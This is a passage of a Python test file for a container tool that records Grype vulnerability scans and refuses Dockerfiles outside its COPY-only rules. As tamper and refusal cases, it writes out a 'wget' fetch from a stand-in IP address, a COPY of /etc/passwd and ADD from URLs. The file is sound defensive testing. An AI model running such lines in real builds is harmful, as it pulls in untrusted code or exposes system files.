                                                   "rebuild them, or see docs/tool-freshness.md for a waiver")


def test_doctor_warns_when_the_image_scans_cannot_be_read(tmp_path, monkeypatch):
    # Pins behavior: a record that cannot be read and a daemon that cannot be named are each a warning with the reason.
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _built(tmp_path, monkeypatch)
    path = _write_record("{not json")
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail.startswith(f"cannot read the image scans: the scan record {path} cannot be read (")) == (doctor.WARN, True)

    def no_daemon():
        raise daemons.DaemonError("no docker command line")

    monkeypatch.setattr(doctor.daemons, "lanes", no_daemon)
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, "cannot read the image scans: no docker command line")


def _tarball(binary=b"#!/bin/sh\necho grype\n"):
    out = io.BytesIO()
    with tarfile.open(fileobj=out, mode="w:gz") as tar:
        info = tarfile.TarInfo("grype")
        info.size = len(binary)
        tar.addfile(info, io.BytesIO(binary))
    return out.getvalue()


def test_the_grype_pin_matches_the_freshness_workflow_and_a_tarball_off_the_pin_is_refused(monkeypatch):
    steps = yaml.safe_load((REPO / ".github" / "workflows" / "tool-freshness.yml").read_text())["jobs"]["check"]["steps"]
    env = next(s["env"] for s in steps if s.get("name", "").startswith("Install Grype"))
    assert (env["VERSION"], env["SHA256"]) == (imagescan.GRYPE_VERSION, imagescan.GRYPE_SHA256["linux_amd64"])
    monkeypatch.setattr(imagescan, "platform_name", lambda: "linux_amd64")
    monkeypatch.setattr(imagescan, "_download", lambda url: _tarball())
    with pytest.raises(images.ImageError, match=r"^the Grype download .* has SHA-256 [0-9a-f]{64}, not the pinned "):
        imagescan.grype()
    assert not imagescan.grype_path().exists()


def test_a_scan_writes_the_record_under_the_image_id(tmp_path, monkeypatch):
    seen = _built(tmp_path, monkeypatch)
    saved = []

    def save(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "save"]:
            saved.append(args)
            Path(args[args.index("-o") + 1]).write_bytes(b"tar")
            return subprocess.CompletedProcess(cmd, 0, "", "")
        return inspect(cmd, **kw)

    inspect = images.subprocess.run
    monkeypatch.setattr(images.subprocess, "run", save)
    record = {"image_id": IMAGE_ID, "scanned": "2026-10-25T08:00:00+00:00", "grype_version": imagescan.GRYPE_VERSION,
              "db_built": "2026-10-25T04:00:00Z", "findings": [_finding("CVE-2026-2", "High")]}

    class Freshness:
        @staticmethod
        def local_record(target, image_id, grype, *, home):
            assert target.startswith("docker-archive:") and target.endswith("image.tar") and image_id == IMAGE_ID
            assert home == _home() / "grype"
            return dict(record)

    monkeypatch.setattr(imagescan, "freshness", lambda: Freshness)
    monkeypatch.setattr(imagescan, "grype", lambda: "/fake/grype")
    [(folder, wrote)] = imagescan.scan(["box"], tmp_path, daemon=daemons.lanes())
    assert folder == "box"
    # The record carries the folder hash in the scanned image's knight.src label, so a rebuild under a new id finds it.
    assert json.loads((_home() / "freshness" / f"{'a' * 64}.json").read_text()) == wrote == record | {
        "image": images.tag("box", tmp_path), "folder": "box", "source_sha256": images.source_sha256("box", tmp_path)}
    assert saved and saved[0][-1] == IMAGE_ID and ["image", "inspect", "--format", "{{.Id}}", images.tag("box", tmp_path)] in seen
    assert ["image", "inspect", "--format", '{{index .Config.Labels "knight.src"}}', IMAGE_ID] in seen



# A scan never clears findings with less knowledge than found them. Each test that names a
# record staying failed before its fix: imagescan.scan wrote every new record over the old one with no comparison.


def _scan_answers(tmp_path, monkeypatch, answer, image_id=IMAGE_ID):
    """Scan box once on a daemon that holds it as `image_id`, with a stand-in local_record that answers `answer`."""
    _built(tmp_path, monkeypatch, image_id=image_id)
    inspect = images.subprocess.run

    def save(cmd, **kw):
        args = dockerargv.args(cmd)
        if args[:2] == ["image", "save"]:
            Path(args[args.index("-o") + 1]).write_bytes(b"tar")
            return subprocess.CompletedProcess(cmd, 0, "", "")
        return inspect(cmd, **kw)

    class Freshness:
        @staticmethod
        def local_record(target, image_id, grype, **kw):
            return {"image_id": image_id, "scanned": datetime.now(UTC).isoformat(), "grype_version": imagescan.GRYPE_VERSION} | answer

    monkeypatch.setattr(images.subprocess, "run", save)
    monkeypatch.setattr(imagescan, "freshness", lambda: Freshness)
    monkeypatch.setattr(imagescan, "grype", lambda: "/fake/grype")
    [(folder, record)] = imagescan.scan(["box"], tmp_path, daemon=daemons.lanes())
    assert folder == "box"
    return record


def _kept_words(path, image_id, count, old_db, gap):
    return (f"this scan was not kept: the record {path} for {image_id[:19]} lists {count} fixable Critical or High finding"
            f"{'' if count == 1 else 's'} found with a database of {old_db}, and {gap}; a scan never clears findings with "
            "less knowledge than found them, so that record stays (docs/tool-freshness.md)")


def test_a_scan_with_an_older_database_does_not_clear_a_refusing_record(tmp_path, monkeypatch):
    _box(tmp_path)
    path = _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))
    before = path.read_bytes()
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": "2026-11-01T04:00:00Z", "findings": []})
    assert path.read_bytes() == before
    assert got["kept"] == _kept_words(path, IMAGE_ID, 2, "2026-11-10T04:00:00Z",
                                      "this scan's database of 2026-11-01T04:00:00Z is older")
    with pytest.raises(images.ImageError, match="is refused: "):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


@pytest.mark.parametrize("db_built", [None, "soon", "2036-01-01T00:00:00Z"], ids=["no-date", "unreadable", "future"])
def test_a_scan_with_no_database_date_does_not_clear_a_refusing_record(tmp_path, monkeypatch, db_built):
    _box(tmp_path)
    path = _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))
    before = path.read_bytes()
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": db_built, "findings": []})
    assert path.read_bytes() == before
    assert got["kept"] == _kept_words(path, IMAGE_ID, 2, "2026-11-10T04:00:00Z", "this scan's database is of unknown age")


def test_a_clean_scan_with_a_database_as_new_or_newer_replaces_a_refusing_record(tmp_path, monkeypatch):
    _box(tmp_path)
    path = _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))
    for built in ("2026-11-10T04:00:00Z", "2026-11-12T04:00:00Z"):
        got = _scan_answers(tmp_path, monkeypatch, {"db_built": built, "findings": []})
        assert "kept" not in got
        assert json.loads(path.read_text()) == got
        _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))


def test_a_refusing_record_with_no_database_date_is_not_cleared_by_any_scan(tmp_path, monkeypatch):
    # An older record that names no date cannot be shown to know less than a new scan, so it stays.
    _box(tmp_path)
    path = _record(scanned=_ago(2), db_built=False, image=images.tag("box", tmp_path))
    before = path.read_bytes()
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": _ago(0), "findings": []})
    assert path.read_bytes() == before
    assert got["kept"] == _kept_words(path, IMAGE_ID, 2, None, "that record's database is of unknown age, so this scan "
                                      "cannot be shown to know as much")


def test_a_new_scan_may_always_add_a_refusal(tmp_path, monkeypatch):
    # Pins behavior: over a clean record, a scan that finds something is written whatever its database date says.
    _box(tmp_path)
    path = _record(findings=[], scanned=_ago(2), db_built=_ago(2), image=images.tag("box", tmp_path))
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": [_finding("CVE-2026-9", "High")]})
    assert "kept" not in got and json.loads(path.read_text()) == got
    with pytest.raises(images.ImageError, match=r"is refused: .*\(CVE-2026-9\)"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


def test_a_weaker_clean_scan_of_a_new_id_under_a_refused_tag_writes_no_record(tmp_path, monkeypatch):
    # The same tag is the same folder hash: a rebuild that kept the packages has a new id, and a weaker clean scan of it
    # writes nothing, so it cannot read as a clean record over the refusal of its earlier id.
    _box(tmp_path)
    old = _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": []}, image_id=OTHER_ID)
    assert got["kept"] == _kept_words(old, IMAGE_ID, 2, "2026-11-10T04:00:00Z", "this scan's database is of unknown age")
    assert not images.record_path(OTHER_ID).exists()
    # A scan of the new id that finds something adds a refusal, so it is written.
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": [_finding("CVE-2026-9", "High")]}, image_id=OTHER_ID)
    assert "kept" not in got and json.loads(images.record_path(OTHER_ID).read_text()) == got


def _same_bytes_refusal(tmp_path, source):
    """A refusing record under IMAGE_ID for box2, a folder whose files are byte for byte box's: its folder hash is
    `source`, and its tag differs from box's by the folder name alone."""
    _box(tmp_path)
    box2 = images.tag("box", tmp_path).replace("knight-box:", "knight-box2:", 1)
    path = _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=box2, source=source)
    assert box2 != images.tag("box", tmp_path)
    return path


@pytest.mark.parametrize("db_built", [None, "2026-11-01T04:00:00Z"], ids=["no-date", "older"])
def test_a_weaker_clean_scan_under_another_tag_of_the_same_folder_hash_writes_no_record(tmp_path, monkeypatch, db_built):
    # Two folders with the same bytes have one folder hash and two tags.
    # A weaker clean scan of box under a new id was written, since the refusal is box2's under another tag, and box then
    # ran though earlier_refusal had refused it by that hash. A refusal now follows the folder hash as well as the tag.
    _box(tmp_path)
    old = _same_bytes_refusal(tmp_path, images.source_sha256("box", tmp_path))
    before = old.read_bytes()
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": db_built, "findings": []}, image_id=OTHER_ID)
    gap = ("this scan's database is of unknown age" if db_built is None
           else f"this scan's database of {db_built} is older")
    assert got["kept"] == _kept_words(old, IMAGE_ID, 2, "2026-11-10T04:00:00Z", gap)
    assert not images.record_path(OTHER_ID).exists() and old.read_bytes() == before
    with pytest.raises(images.ImageError, match=r"is refused: it has no scan record of its own"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


def test_a_refusal_of_another_folder_hash_under_another_tag_holds_no_scan_back(tmp_path, monkeypatch):
    # Pins the reach of the rule above: a refusing record of another tag AND another folder hash is another build, so a
    # clean scan of box with an older database is written and box runs.
    old = _same_bytes_refusal(tmp_path, "f" * 64)
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": "2026-11-01T04:00:00Z", "findings": []}, image_id=OTHER_ID)
    assert "kept" not in got and json.loads(images.record_path(OTHER_ID).read_text()) == got
    assert got["source_sha256"] == images.source_sha256("box", tmp_path) and old.exists()
    images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


@pytest.mark.parametrize("source", [None, "not-a-folder-hash"], ids=["none", "not-a-hash"])
def test_a_scan_and_a_refusal_with_no_folder_hash_between_them_are_not_matched_by_it(tmp_path, source):
    # The folder-hash clause matches only a full hash, so a missing or malformed
    # source_sha256 on both sides does not read as one folder. Kills the two survivors of the guard.
    _record(scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image="knight-box2:" + "e" * 16, source=source)
    new = {"image_id": OTHER_ID, "image": "knight-box:" + "f" * 16, "scanned": _ago(0), "db_built": None, "findings": []}
    if source is not None:
        new["source_sha256"] = source
    assert images.not_kept(new) is None


@pytest.mark.parametrize("body", [[], "text", 3, None], ids=["list", "string", "number", "null"])
def test_a_file_in_the_freshness_folder_that_is_not_a_json_object_is_left_out_and_named(tmp_path, monkeypatch, body):
    # A file there that is JSON but not an object made _refusing raise
    # AttributeError, so every knight tools scan ended in a Python error until the file was gone. It is now left out
    # of the keep decision, a refusal beside it still holds a weaker scan back, and left_out_records names it for the
    # command to print.
    _box(tmp_path)
    odd = _home() / "freshness" / f"{'d' * 64}.json"
    odd.parent.mkdir(parents=True, exist_ok=True)
    odd.write_text(json.dumps(body))
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": []})
    assert "kept" not in got and json.loads(images.record_path(IMAGE_ID).read_text()) == got
    assert images.left_out_records() == [(odd, "is JSON but not a JSON object")]
    old = _record(image_id=THIRD_ID, scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path))
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": []}, image_id=OTHER_ID)
    assert got["kept"] == _kept_words(old, THIRD_ID, 2, "2026-11-10T04:00:00Z", "this scan's database is of unknown age")
    assert odd.read_text() == json.dumps(body)


@pytest.mark.parametrize("broken", [{"findings": "none"}, {"image_id": IMAGE_ID}, {"image_id": None}],
                         ids=["findings-not-a-list", "another-id", "no-id"])
def test_a_json_object_under_the_same_tag_and_hash_that_is_not_a_scan_record_is_named(tmp_path, monkeypatch, broken):
    # Review early note on f980c057: a JSON object that scan_record refuses is a third kind of file the keep decision
    # leaves out. Under box's tag and folder hash it lets a weaker clean scan through (the documented way out, kept), and
    # it was skipped with no word. left_out_records now names it, so knight tools scan warns of it.
    _box(tmp_path)
    path = _record(image_id=THIRD_ID, scanned=_ago(2), db_built="2026-11-10T04:00:00Z", image=images.tag("box", tmp_path),
                   source=images.source_sha256("box", tmp_path))
    path.write_text(json.dumps(json.loads(path.read_text()) | broken))
    assert images.left_out_records() == [(path, "is not a scan record")]
    got = _scan_answers(tmp_path, monkeypatch, {"db_built": None, "findings": []}, image_id=OTHER_ID)
    assert "kept" not in got and images.record_path(OTHER_ID).exists()


def test_a_copy_of_a_valid_record_filed_under_another_id_is_named_and_the_record_is_not(tmp_path):
    # A valid record's body read through the image id it names finds the record, so
    # only the check that the file is filed under that id tells a copy from the record. _refusing takes the record and
    # leaves the copy out; left_out_records names the copy alone.
    good = _record()
    copy = images.record_path(OTHER_ID)
    copy.write_bytes(good.read_bytes())
    assert images.left_out_records() == [(copy, "is not a scan record")]


def test_left_out_records_names_a_file_that_is_not_json_and_nothing_for_good_records(tmp_path):
    assert images.left_out_records() == []
    _record()
    assert images.left_out_records() == []
    bad = _home() / "freshness" / f"{'d' * 64}.json"
    bad.write_text("{not json")
    [(path, why)] = images.left_out_records()
    assert path == bad and why.startswith("cannot be read as JSON ("), why


def _store(monkeypatch, held):
    """A daemon's store of images: `held` maps a tag to its id and its knight.src label. An inspect reads the store by tag or id, a
    save writes a stand-in archive, and a build adds its tag unless its Dockerfile copies artifacts/ its context lacks,
    which fails as Docker's COPY does. Returns each command as ("inspect", "save" or "build", tag or id), in order."""
    store = dict(held)
    seen = []

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        assert kw.get("timeout"), f"docker {args} has no time limit"
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"]:
            seen.append(("inspect", args[-1]))
            # Docker finds an image by its id as well as by a tag.
            held = store.get(args[-1]) or next((each for each in store.values() if each[0] == args[-1]), None)
            if held is None:
                return subprocess.CompletedProcess(cmd, 1, "", f"Error: No such image: {args[-1]}\n")
            return subprocess.CompletedProcess(cmd, 0, held[0 if args[3] == "{{.Id}}" else 1] + "\n", "")
        if args[:2] == ["image", "save"]:
            seen.append(("save", args[-1]))
            Path(args[args.index("-o") + 1]).write_bytes(b"tar")
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if args[0] == "build":
            tag, context = args[args.index("-t") + 1], Path(args[-1])
            seen.append(("build", tag))
            if "artifacts/" in (context / "Dockerfile").read_text() and not (context / "artifacts").is_dir():
                return subprocess.CompletedProcess(cmd, 1, "", "COPY failed: file not found in build context: artifacts\n")
            store[tag] = (OTHER_ID, args[args.index("--label") + 1].removeprefix("knight.src="))
            return subprocess.CompletedProcess(cmd, 0, OTHER_ID + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    return seen


def test_a_scan_skips_a_third_party_folder_that_was_not_installed_and_scans_the_rest(monkeypatch):
    # knight tools scan built every folder it lists, nmap's among them: with no verified artifacts nmap's build failed
    # and the scan stopped there, so no folder after it was scanned. A third-party folder is now scanned only under the
    # tag the manifest recorded, never built, and one not installed is skipped with the reason.
    seen = _store(monkeypatch, {images.tag("guard"): (IMAGE_ID, images.source_sha256("guard"))})

    class Freshness:
        @staticmethod
        def local_record(target, image_id, grype, *, home):
            return {"image_id": image_id, "scanned": "2026-10-25T08:00:00+00:00", "grype_version": imagescan.GRYPE_VERSION,
                    "db_built": "2026-10-25T04:00:00Z", "findings": []}

    monkeypatch.setattr(imagescan, "freshness", lambda: Freshness)
    monkeypatch.setattr(imagescan, "grype", lambda: "/fake/grype")
    fakebackend.uninstalled()
    assert [folder for folder, _ in imagescan.scan(["nmap", "guard"], daemon=daemons.lanes())] == ["guard"]
    assert not [tag for what, tag in seen if what == "build"], seen
    skipped = []
    imagescan.scan(["nmap"], daemon=daemons.lanes(), skipped=lambda folder, why: skipped.append((folder, why)))
    [(folder, why)] = skipped
    assert folder == "nmap" and why.startswith("tool_not_installed: build folder nmap "), why
    fakebackend.installed("nmap", image_id=IMAGE_ID)
    tag = fakebackend.supply.manifest()["nmap"].tag
    seen = _store(monkeypatch, {tag: (IMAGE_ID, fakebackend.supply.manifest()["nmap"].context_sha256)})
    [(folder, record)] = imagescan.scan(["nmap"], daemon=daemons.lanes())
    assert (folder, record["image"], record["image_id"]) == ("nmap", tag, IMAGE_ID)
    assert not [t for what, t in seen if what == "build"], seen


def test_ensure_and_the_scan_name_an_untrusted_machine_lock_tool_state_untrusted(monkeypatch):
    # A machine lock Knight cannot trust gave images.ensure a bare ImageError, which a call
    # classed infra_fatal; it is now NotInstalled with the tool_state_untrusted code, which the call classes policy, and
    # the scan names the same code. The scan used to stop there, so guard was never scanned; the
    # folder is now skipped with that reason, and the folders after it are still scanned.
    from knight import paths, supply

    seen = _store(monkeypatch, {images.tag("guard"): (IMAGE_ID, images.source_sha256("guard"))})

    class Freshness:
        @staticmethod
        def local_record(target, image_id, grype, *, home):
            return {"image_id": image_id, "scanned": "2026-10-25T08:00:00+00:00", "grype_version": imagescan.GRYPE_VERSION,
                    "db_built": "2026-10-25T04:00:00Z", "findings": []}

    monkeypatch.setattr(imagescan, "freshness", lambda: Freshness)
    monkeypatch.setattr(imagescan, "grype", lambda: "/fake/grype")
    paths.private_dir(supply.machine_lock_path().parent)
    paths.replace_private(supply.machine_lock_path(), b"{}")
    supply.machine_lock_path().chmod(0o644)
    with pytest.raises(images.NotInstalled, match=r"^tool_state_untrusted: the machine lock .* is not owner-only"):
        images.ensure("nmap", daemon=daemons.lanes())
    skipped = []
    found = imagescan.scan(["nmap", "guard"], daemon=daemons.lanes(),
                           skipped=lambda folder, why: skipped.append((folder, why)))
    [(folder, why)] = skipped
    assert folder == "nmap" and re.match(r"tool_state_untrusted: the machine lock .* is not owner-only", why), why
    assert [name for name, _ in found] == ["guard"]
    assert not [tag for what, tag in seen if what == "build"], seen

# --- the bake path: a COPY only Dockerfile on knight-re ------------------------------------------------

BASE = "alpine@sha256:" + "c" * 64
RE_DAEMON = "unix:///x/knight-re/sock/docker.sock"
# How every refusal of an image on knight-re begins.
RE_REFUSED = (r"^image builds on knight-re are refused: its images come from knight re images export on the lanes daemon, "
              r"loaded by sandbox/vm/knight-re\.sh build; ")


def _bake_box(tmp_path, dockerfile=None):
    """A folder with a pinned base, one script and a COPY only Dockerfile, unless `dockerfile` replaces it."""
    folder = tmp_path / "containers/box"
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "tool.sh").write_text("#!/bin/sh\nexec cat\n")
    (folder / "Dockerfile").write_text(dockerfile if dockerfile is not None else (
        f"# a bake: nothing runs and nothing is fetched\nFROM {BASE}\nCOPY tool.sh /usr/local/bin/tool\nUSER 65534\n"
        'LABEL org.example.purpose="test"\nENTRYPOINT ["/usr/local/bin/tool"]\n'))
    return folder


def _re_daemon(monkeypatch, base_present=True, built_id=IMAGE_ID, onbuild="null"):
    """knight-re's daemon, faked: it holds the base only when `base_present`, and the box image only once built."""
    seen = []
    built = []

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        seen.append(args)
        assert kw.get("timeout"), f"docker {args} has no time limit"
        assert kw.get("env", {}).get("DOCKER_CONFIG"), f"docker {args} ran without the empty DOCKER_CONFIG"
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"] and args[-1] == BASE:
            if not base_present:
                return subprocess.CompletedProcess(cmd, 1, "", f"Error: No such image: {BASE}\n")
            return subprocess.CompletedProcess(cmd, 0, onbuild + "\n", "")
        if args[:2] == ["image", "inspect"]:
            if not built:
                return subprocess.CompletedProcess(cmd, 1, "", "Error: No such image\n")
            return subprocess.CompletedProcess(cmd, 0, (built_id if args[3] == "{{.Id}}" else built[0]) + "\n", "")
        if args[0] == "build":
            built.append(args[args.index("--label") + 1].removeprefix("knight.src="))
            return subprocess.CompletedProcess(cmd, 0, built_id + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    return seen, daemons.Daemon("knight-re", RE_DAEMON)


def test_a_bake_of_a_second_image_asks_what_its_build_asks(tmp_path, monkeypatch):
    """Failed before: a bake asked nothing, so a caller wired in later would have made a second image
    from a folder nobody reviewed or said yes to."""
    folder, asked = _bake_box(tmp_path), []
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **k: pytest.fail(f"a docker command ran: {cmd!r}"))
    monkeypatch.setattr(images, "second_refusal", lambda name, root=None, full=None: asked.append((name, root, full)) or "no yes stands")
    with pytest.raises(images.NotInstalled, match="^no yes stands$"):
        images.bake("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))
    assert asked == [("box", tmp_path, images.source_sha256("box", tmp_path))] and folder.is_dir()


def test_a_bake_with_a_run_line_is_refused(tmp_path, monkeypatch):
    _bake_box(tmp_path, f"FROM {BASE}\nRUN apk add curl\nCOPY tool.sh /tool\n")
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **k: pytest.fail(f"a docker command ran: {cmd!r}"))
    with pytest.raises(images.ImageError, match=r"^cannot bake box: line 2, 'RUN apk add curl': RUN is refused; "):
        images.bake("box", tmp_path, daemon=daemons.Daemon("knight-re", RE_DAEMON))


@pytest.mark.parametrize(("body", "line", "why"), [
    (f"FROM {BASE}\nADD https://example.com/x /x\n", 2, "ADD is refused"),
    ("FROM alpine:3.24\n", 1, "FROM must name its base as <name>@sha256:<64 hexadecimal characters>"),
    ("FROM scratch\n", 1, "FROM must name its base"),
    (f"FROM {BASE} AS x\n", 1, "FROM must name its base"),
    (f"FROM --platform=linux/arm64 {BASE}\n", 1, "FROM must name its base"),
    (f"FROM {BASE}\nFROM {BASE}\n", 2, "a bake has exactly one FROM"),
    ("COPY tool.sh /tool\n", 1, "the first instruction must be FROM"),
    (f"FROM {BASE}\nCOPY --from=x /bin/sh /sh\n", 2, "COPY takes no flag"),
    (f"FROM {BASE}\nCOPY --chown=0:0 tool.sh /tool\n", 2, "COPY takes no flag"),
    (f"FROM {BASE}\nCOPY ../x /x\n", 2, "a source must stay inside the folder"),
    (f"FROM {BASE}\nCOPY /etc/passwd /x\n", 2, "a source must be a relative path"),
    (f"FROM {BASE}\nCOPY missing.sh /x\n", 2, "missing.sh is not a file in the folder"),
    (f"FROM {BASE}\nCOPY *.sh /x/\n", 2, "a source must be a plain file name"),
    (f"FROM {BASE}\nCOPY https://example.com/x /x\n", 2, "a source must be a plain file name"),
    (f"FROM {BASE}\nCOPY tool.sh\n", 2, "COPY needs a source and a destination"),
    (f"# syntax=docker/dockerfile:1\nFROM {BASE}\n", 1, "parser directives are refused"),
    (f"#  Syntax = docker/dockerfile:1\nFROM {BASE}\n", 1, "parser directives are refused"),
    (f"# escape=`\nFROM {BASE}\n", 1, "parser directives are refused"),
    (f"FROM {BASE}\nCOPY tool.sh \\\n  /tool\n", 2, "line continuations are refused"),
    (f"FROM {BASE}\nCOPY <<EOF /x\nhi\nEOF\n", 2, "heredocs are refused"),
    (f"FROM {BASE}\nENTRYPOINT /usr/local/bin/tool\n", 2, "ENTRYPOINT must be a JSON array of strings"),
    (f"FROM {BASE}\nENTRYPOINT []\n", 2, "ENTRYPOINT must be a JSON array of strings"),
    (f"FROM {BASE}\nLABEL knight.src=abc\n", 2, "the knight.src label is Knight's own"),
    (f"FROM {BASE}\nUSER $UID\n", 2, "USER takes one user name or id"),
    (f"FROM {BASE}\nENV A=b\n", 2, "ENV is refused"),
    (f"FROM {BASE}\nARG X\n", 2, "ARG is refused"),
    (f"FROM {BASE}\nonbuild RUN id\n", 2, "ONBUILD is refused"),
    (f"FROM {BASE}\nCMD [\"x\"]\n", 2, "CMD is refused"),
    (f"FROM {BASE}\nWORKDIR /x\n", 2, "WORKDIR is refused"),
    ("# nothing here\n", None, "the Dockerfile has no FROM line"),
])
def test_a_bake_outside_the_copy_only_rules_is_refused_with_the_line(tmp_path, body, line, why):
    folder = _bake_box(tmp_path, body)
    refusal = images.bake_refusal(body, folder)
    assert refusal is not None and why in refusal, refusal
    if line is not None:
        assert refusal.startswith(f"line {line}, {body.splitlines()[line - 1].strip()!r}: "), refusal


def test_the_copy_only_rules_accept_the_bake_folder(tmp_path):
    folder = _bake_box(tmp_path)
    assert images.bake_refusal((folder / "Dockerfile").read_text(), folder) is None
    (folder / "sub").mkdir()
    (folder / "sub" / "conf").write_text("x\n")
    assert images.bake_refusal(f"from {BASE}\n\ncopy tool.sh sub/conf ./Dockerfile /opt/\n", folder) is None


def test_a_bake_source_that_is_a_folder_is_refused(tmp_path):
    folder = _bake_box(tmp_path)
    (folder / "sub").mkdir()
    (folder / "sub" / "conf").write_text("x\n")
    assert "sub is not a file in the folder" in images.bake_refusal(f"FROM {BASE}\nCOPY sub /opt/\n", folder)


def test_a_bake_of_copy_only_builds(tmp_path, monkeypatch):
    _bake_box(tmp_path)
    seen, daemon = _re_daemon(monkeypatch)
    full = images.source_sha256("box", tmp_path)
    wanted = images.bake("box", tmp_path, daemon=daemon)
    assert wanted == f"knight-box:{full[:16]}" == images.tag("box", tmp_path)
    [build] = [a for a in seen if a[0] == "build"]
    # The context is a private copy of the folder, never the folder itself.
    assert build[:-1] == ["build", "-q", "--pull=false", "--network", "none", "--label", f"knight.src={full}", "-t", wanted]
    assert Path(build[-1]).name == "box" and Path(build[-1]) != tmp_path / "containers/box"
    assert ["image", "inspect", "--format", "{{json .Config.OnBuild}}", BASE] in seen
    assert not [a for a in seen if "pull" in a]
    assert images.image_id(wanted, daemon=daemon) == IMAGE_ID
    # A second bake finds the image under its full hash and builds nothing.
    seen.clear()
    assert images.bake("box", tmp_path, daemon=daemon) == wanted
    assert [a[0] for a in seen] == ["image"]


@pytest.mark.parametrize("edit_at", ["inspect", "build"])
def test_a_bake_builds_the_copy_it_checked_when_the_folder_changes(tmp_path, monkeypatch, edit_at):
    # The operator appends a RUN line to the Dockerfile after bake_refusal passed it: while Knight asks the daemon for
    # the image, or just before docker build reads its context. The build reads the checked copy, the RUN never reaches
    # it, and the label is the hash of the bytes built.
    _bake_box(tmp_path)
    original = _tree(tmp_path / "containers/box")
    full = images.source_sha256("box", tmp_path)
    seen, daemon = _re_daemon(monkeypatch)
    faked = images.subprocess.run
    builds = []

    def edit():
        with (tmp_path / "containers/box" / "Dockerfile").open("a") as f:
            f.write("RUN wget -O /x http://203.0.113.7/x\n")

    def run(cmd, **kw):
        args = dockerargv.args(cmd)
        if (edit_at == "inspect" and args[:2] == ["image", "inspect"] and args[-1] != BASE) or (edit_at == "build" and args[0] == "build"):
            edit()
        if args[0] == "build":
            context = Path(args[-1])
            builds.append((_tree(context), images._tree_sha256("box", context), args[args.index("--label") + 1]))
        return faked(cmd, **kw)

    monkeypatch.setattr(images.subprocess, "run", run)
    assert images.bake("box", tmp_path, daemon=daemon) == f"knight-box:{full[:16]}"
    [(tree, built_hash, label)] = builds
    assert tree == original and b"RUN" not in tree["Dockerfile"]
    assert label == f"knight.src={built_hash}" and built_hash == full


def test_a_bake_whose_folder_changes_before_the_copy_refuses(tmp_path, monkeypatch):
    # An edit after the folder hash and before the copy reaches the copy, whose hash then refuses it before Docker is asked.
    _bake_box(tmp_path)
    seen, daemon = _re_daemon(monkeypatch)
    full = images.source_sha256("box", tmp_path)
    real_copytree = shutil.copytree

    def copytree(src, dst, **kw):
        with (Path(src) / "Dockerfile").open("a") as f:
            f.write("RUN id\n")
        return real_copytree(src, dst, **kw)

    monkeypatch.setattr(images.shutil, "copytree", copytree)
    with pytest.raises(images.SourceMoved, match=rf"^build folder box changed after its hash was taken: the copy Knight bakes from hashes to [0-9a-f]{{12}}, not {full[:12]}"):
        images.bake("box", tmp_path, daemon=daemon)
    assert seen == []


def test_a_bake_bound_to_another_hash_refuses_before_docker_is_asked(tmp_path, monkeypatch):
    # As for ready: a call's exec_sha256 names the folder by its full hash, and a folder that hashes to anything else is never baked.
    _bake_box(tmp_path)
    seen, daemon = _re_daemon(monkeypatch)
    full = images.source_sha256("box", tmp_path)
    with pytest.raises(images.SourceMoved, match=r"^build folder box changed after the call's exec_sha256 was taken: it hashes to [0-9a-f]{12} now"):
        images.bake("box", tmp_path, daemon=daemon, bound=images.build_ref("box", "0" * 64))
    assert seen == []
    assert images.bake("box", tmp_path, daemon=daemon, bound=images.build_ref("box", full)) == f"knight-box:{full[:16]}"


def test_a_bake_on_a_base_with_onbuild_triggers_is_refused(tmp_path, monkeypatch):
    # A base image's ONBUILD triggers run inside the child's build, so a base that carries one would bake a RUN or an ADD.
    _bake_box(tmp_path)
    seen, daemon = _re_daemon(monkeypatch, onbuild='["ADD https://example.com/x /x"]')
    with pytest.raises(images.ImageError, match=rf"^cannot bake box: the base {BASE} carries ONBUILD triggers"):
